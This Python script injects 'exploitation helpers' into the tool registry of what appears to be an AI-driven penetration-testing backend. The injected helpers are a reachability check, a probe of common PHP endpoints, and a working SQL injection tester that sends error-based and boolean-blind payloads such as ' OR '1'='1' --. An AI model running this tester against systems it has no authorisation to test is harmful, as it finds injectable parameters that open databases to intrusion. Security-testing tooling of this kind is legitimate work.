"""Script to inject pre-flight + exploitation helpers into registry.py"""

NEW_CODE = r'''
# ─────────────────────────────────────────────────────────────────────────────────
# PRE-FLIGHT & EXPLOITATION HELPERS
# ─────────────────────────────────────────────────────────────────────────────────

COMMON_INJECTABLE_PATHS: list[str] = [
    "/listproducts.php?cat=1",
    "/product.php?id=1",
    "/cat.php?id=1",
    "/news.php?id=1",
    "/article.php?id=1",
    "/item.php?id=1",
    "/showimage.php?file=test",
    "/index.php?id=1",
    "/search.php?query=test",
    "/view.php?id=1",
    "/page.php?id=1",
    "/read.php?id=1",
    "/detail.php?id=1",
    "/show.php?id=1",
    "/content.php?id=1",
]


async def _check_target_reachable(url: str, timeout: float = 6.0) -> dict:
    """Quick DNS + HTTP reachability check before running expensive tools."""
    import urllib.error
    import urllib.request
    if not url.startswith("http"):
        url = f"http://{url}"
    parsed = urlparse(url)
    host = parsed.hostname or url.split("/")[0]
    try:
        socket.gethostbyname(host)
    except socket.gaierror:
        return {
            "reachable": False, "url": url,
            "error": f"DNS resolution failed: host '{host}' does not exist",
            "suggestion": (
                "Target domain does not exist. Use a known vulnerable test site:\n"
                "  testphp.vulnweb.com  — Acunetix demo (SQLi, XSS, LFI)\n"
                "  demo.testfire.net    — IBM demo bank app\n"
                "  juice-shop.herokuapp.com — OWASP Juice Shop"
            ),
        }
    try:
        req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0 (KaliAI Security Scanner)"})
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return {"reachable": True, "status_code": resp.status, "url": url}
    except urllib.error.HTTPError as e:
        return {"reachable": True, "status_code": e.code, "url": url}
    except Exception as e:
        return {
            "reachable": False, "url": url, "error": str(e),
            "suggestion": "Target may be offline or behind a firewall. Try testphp.vulnweb.com.",
        }


async def _discover_injectable_endpoint(base_url: str, timeout: float = 5.0) -> str | None:
    """Try common injectable paths on the base URL and return the first HTTP 200 URL."""
    import urllib.request
    import urllib.error
    if not base_url.startswith("http"):
        base_url = f"http://{base_url}"
    parsed = urlparse(base_url)
    root = f"{parsed.scheme}://{parsed.netloc}"
    for path in COMMON_INJECTABLE_PATHS:
        candidate = root + path
        try:
            req = urllib.request.Request(candidate, headers={"User-Agent": "Mozilla/5.0"})
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                if resp.status == 200:
                    return candidate
        except Exception:
            continue
    return None


async def _python_sqli_test(url: str) -> dict:
    """
    Pure-Python SQL injection tester - no sqlmap needed.
    Tests boolean-blind and error-based SQLi on URL parameters.
    """
    import urllib.parse
    import urllib.request
    import urllib.error
    parsed = urlparse(url)
    if not parsed.query:
        return {"injectable": False, "url": url, "reason": "No query parameters to test"}
    params = dict(urllib.parse.parse_qsl(parsed.query))
    base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
    BOOLEAN_PAIRS = [
        ("' OR '1'='1' --", "' OR '1'='2' --"),
        ("1 OR 1=1", "1 OR 1=2"),
        ("1' AND '1'='1", "1' AND '1'='2"),
        ("' OR 1=1--", "' OR 1=2--"),
    ]
    ERROR_PAYLOADS = ["'", "''", "1'", '1"']
    ERROR_SIGS = [
        "sql", "mysql", "syntax error", "warning:", "you have an error",
        "ora-", "pg_query", "sqlite", "odbc", "pdo", "sqlstate", "unterminated",
    ]
    confirmed, evidence = [], []

    def _fetch(test_url: str):
        try:
            req = urllib.request.Request(test_url, headers={"User-Agent": "Mozilla/5.0"})
            with urllib.request.urlopen(req, timeout=8) as r:
                return r.read(8000).decode("utf-8", errors="replace"), r.status
        except urllib.error.HTTPError as e:
            return e.read(2000).decode("utf-8", errors="replace"), e.code
        except Exception as ex:
            return str(ex), 0

    for param in params:
        # 1. Error-based detection
        for ep in ERROR_PAYLOADS:
            test_params = dict(params)
            test_params[param] = ep
            test_url = base + "?" + urllib.parse.urlencode(test_params)
            body, _ = _fetch(test_url)
            bl = body.lower()
            for sig in ERROR_SIGS:
                if sig in bl:
                    confirmed.append(param)
                    evidence.append({"param": param, "payload": ep, "type": "error-based", "signature": sig, "url": test_url})
                    break
            else:
                continue
            break
        # 2. Boolean-blind detection
        if param not in confirmed:
            for tp, fp in BOOLEAN_PAIRS:
                true_p = dict(params)
                true_p[param] = tp
                false_p = dict(params)
                false_p[param] = fp
                tb, _ = _fetch(base + "?" + urllib.parse.urlencode(true_p))
                fb, _ = _fetch(base + "?" + urllib.parse.urlencode(false_p))
                if abs(len(tb) - len(fb)) > 100:
                    confirmed.append(param)
                    evidence.append({"param": param, "true_payload": tp, "false_payload": fp, "type": "boolean-blind", "true_len": len(tb), "false_len": len(fb), "url": base + "?" + urllib.parse.urlencode(true_p)})
                    break
    return {
        "injectable": bool(confirmed),
        "url": url,
        "confirmed_params": confirmed,
        "evidence": evidence,
        "total_params_tested": len(params),
    }


async def _target_check(args: dict) -> dict:
    """Pre-flight DNS + HTTP reachability check for any target."""
    target = args.get("target", "localhost")
    url = target if target.startswith("http") else f"http://{target}"
    result = await _check_target_reachable(url)
    if result["reachable"]:
        result["message"] = f"Target {url} is ONLINE (HTTP {result.get('status_code', '?')})"
    else:
        result["message"] = f"Target {url} UNREACHABLE: {result.get('error', '')}"
    return result


async def _http_sqli_test(args: dict) -> dict:
    """Pure-Python SQL injection tester - works without sqlmap installed."""
    target = args.get("target", "localhost")
    url = target if target.startswith("http") else f"http://{target}"
    reach = await _check_target_reachable(url)
    if not reach["reachable"]:
        return {
            "tool": "http_sqli_test", "injectable": False, "url": url,
            "error": reach.get("error", "Target unreachable"),
            "suggestion": reach.get("suggestion", ""),
        }
    parsed = urlparse(url)
    if not parsed.query:
        disc = await _discover_injectable_endpoint(url)
        if disc:
            result = await _python_sqli_test(disc)
            result["tool"] = "http_sqli_test"
            result["auto_discovered_url"] = disc
            return result
        return {
            "tool": "http_sqli_test", "injectable": False, "url": url,
            "reason": "No query params in URL and no injectable endpoints discovered on common paths",
        }
    result = await _python_sqli_test(url)
    result["tool"] = "http_sqli_test"
    return result

'''

REGISTRY_PATH = r"c:\Users\whiar\.antigravity\kali ai\backend\services\tool_registry\registry.py"

content = open(REGISTRY_PATH, encoding="utf-8").read()
marker = "async def _real_sqlmap_exploit"
idx = content.find(marker)
if idx == -1:
    print("ERROR: marker not found!")
else:
    new_content = content[:idx] + NEW_CODE + "\n" + content[idx:]
    open(REGISTRY_PATH, "w", encoding="utf-8").write(new_content)
    print(f"Done. New size: {len(new_content)} chars")
